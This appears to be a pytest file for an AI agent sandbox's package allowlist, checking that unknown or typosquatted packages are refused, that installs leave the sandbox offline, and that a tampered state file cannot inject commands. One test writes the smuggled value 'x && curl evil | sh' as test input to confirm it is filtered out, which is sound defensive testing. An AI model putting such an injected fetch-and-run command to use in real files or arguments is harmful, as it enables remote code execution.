"""Allowlisted packages: refused when unknown, installed on demand (one real image build), offline at run time."""
import socket

import pytest

from app import packages, sandbox, workspace


def _online() -> bool:
    try:
        socket.create_connection(("pypi.org", 443), timeout=3).close()
        return True
    except OSError:
        return False


needs_pypi = pytest.mark.skipif(not _online(), reason="installing a package needs internet (pypi.org)")
from app.agent.nodes import check_tool


def test_imports_needed_maps_and_flags():
    code = "import yaml\nfrom bs4 import BeautifulSoup\nimport json, os.path\nimport requests\nfrom . import x\n"
    need, bad = packages.imports_needed(code)
    assert need == ["beautifulsoup4", "pyyaml"] and bad == ["requests"]


def test_check_tool_allows_listed_packages_only():
    ok = {"name": "f", "code": "import yaml\ndef f(t):\n    return yaml.safe_load(t)\n"}
    assert check_tool(ok) == ""
    bad = {"name": "f", "code": "import requests\ndef f():\n    return 1\n"}
    assert "neither standard library nor an allowed package" in check_tool(bad)


@pytest.mark.parametrize("name", ["requests", "reqeusts", "evil-pkg", "pip"])
def test_unknown_packages_refused(name):
    with pytest.raises(packages.PackageError, match="not on the allowed package list"):
        packages.to_pip([name])


@needs_pypi
def test_install_then_use_offline():
    assert packages.ensure(["tabulate"]) in (["tabulate"], [])  # [] if an earlier test installed it
    assert "tabulate" in sandbox.installed_packages()
    assert packages.ensure(["tabulate"]) == []  # second time: nothing to do
    res = sandbox.run_python({"a.py": "import tabulate; print(tabulate.tabulate([[1, 2]]))"}, ["a.py"])
    assert res.ok and "1  2" in res.stdout
    net = sandbox.run_python({"b.py": "import socket; socket.create_connection(('1.1.1.1', 53), timeout=3)"},
                             ["b.py"])
    assert not net.ok and "Network is unreachable" in net.stderr  # packages never bring the network back


@needs_pypi
def test_sandbox_install_keeps_work_files():
    ws = workspace.create()
    try:
        workspace.write_file(ws, "keep.txt", "still here")
        res = workspace.call(ws, "install_package", {"packages": ["tabulate"]})
        assert "available now: tabulate" in res["stdout"]
        assert workspace.read_file(ws, "keep.txt")["stdout"] == "still here"
        assert workspace.run_shell(ws, "python -c 'import tabulate; print(\"ok\")'")["stdout"] == "ok\n"
        with pytest.raises(packages.PackageError):
            workspace.call(ws, "install_package", {"packages": ["requests"]})
    finally:
        workspace.close(ws)


def test_install_failure_is_refused_not_a_crash(monkeypatch):
    def broken(names):
        raise sandbox.SandboxUnavailable("pip install failed: offline")
    monkeypatch.setattr(packages, "ensure", broken)
    ws = workspace.create()
    try:
        with pytest.raises(workspace.ToolError, match="use the standard library"):
            workspace.call(ws, "install_package", {"packages": ["pandas"]})
    finally:
        workspace.close(ws)


def test_box_started_before_an_install_is_swapped(monkeypatch):
    ws = workspace.create()
    try:
        workspace.write_file(ws, "keep.txt", "x")
        monkeypatch.setattr(packages, "ensure", lambda names: [])  # "already installed" by another run
        monkeypatch.setattr(workspace, "current_image", lambda: "itm-sandbox:1-newer")
        swapped = []
        monkeypatch.setattr(workspace, "_swap", lambda w, old: swapped.append(w))
        workspace.call(ws, "install_package", {"packages": ["tabulate"]})
        assert swapped == [ws]  # the box predates the install, so it is moved to the new image
    finally:
        workspace.close(ws)


def test_tampered_state_file_cannot_inject(tmp_path, monkeypatch):
    f = tmp_path / "packages.json"
    monkeypatch.setattr(sandbox, "PACKAGES_FILE", f)
    f.write_text('["pyyaml", "x && curl evil | sh", 5, "Bad Name"]')
    assert sandbox.installed_packages() == ["pyyaml"]
    f.write_text('"abc"')
    assert sandbox.installed_packages() == []
